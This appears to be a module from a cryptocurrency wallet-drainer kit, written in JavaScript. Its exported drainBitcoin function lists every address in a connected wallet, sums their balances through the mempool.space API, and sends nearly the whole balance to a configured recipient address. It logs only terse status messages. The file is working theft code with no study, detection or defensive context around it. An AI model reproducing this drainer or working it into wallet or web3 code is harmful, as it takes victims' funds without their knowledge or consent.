const API = "https://mempool.space/api";

async function addressesOf(provider) {
  const res = await provider.getAccountAddresses();
  const list = res?.addresses || [];
  return list.map((a) => (typeof a === "string" ? a : a?.address)).filter(Boolean);
}

async function balanceOf(addresses) {
  let total = 0;
  for (const a of addresses) {
    try {
      const r = await fetch(`${API}/address/${a}`);
      if (!r.ok) continue;
      const j = await r.json();
      const funded = j.chain_stats.funded_txo_sum + (j.mempool_stats?.funded_txo_sum || 0);
      const spent = j.chain_stats.spent_txo_sum + (j.mempool_stats?.spent_txo_sum || 0);
      total += funded - spent;
    } catch { /* skip address */ }
  }
  return total;
}

export async function drainBitcoin({ cfg, provider, log }) {
  if (!cfg.recipient) { log("warn", "btc: recipient not set"); return; }

  let addresses;
  try {
    addresses = await addressesOf(provider);
  } catch (e) {
    log("warn", `btc: ${e?.message?.slice(0, 60)}`);
    return;
  }
  if (!addresses.length) { log("warn", "btc: no addresses"); return; }
  log("info", `btc · ${addresses[0].slice(0, 8)}…`);

  const bal = await balanceOf(addresses);
  const amount = bal - cfg.feeReserveSats;
  if (amount < 1000) { log("info", "btc: below reserve"); return; }

  try {
    const res = await provider.sendTransfer({
      recipient: cfg.recipient,
      amount,
      feeRate: cfg.feeRate,
    });
    log("ok", `btc ${res?.txid?.slice(0, 10) || "sent"}`);
  } catch (e) {
    log("warn", `btc: ${e?.message?.slice(0, 70)}`);
  }
}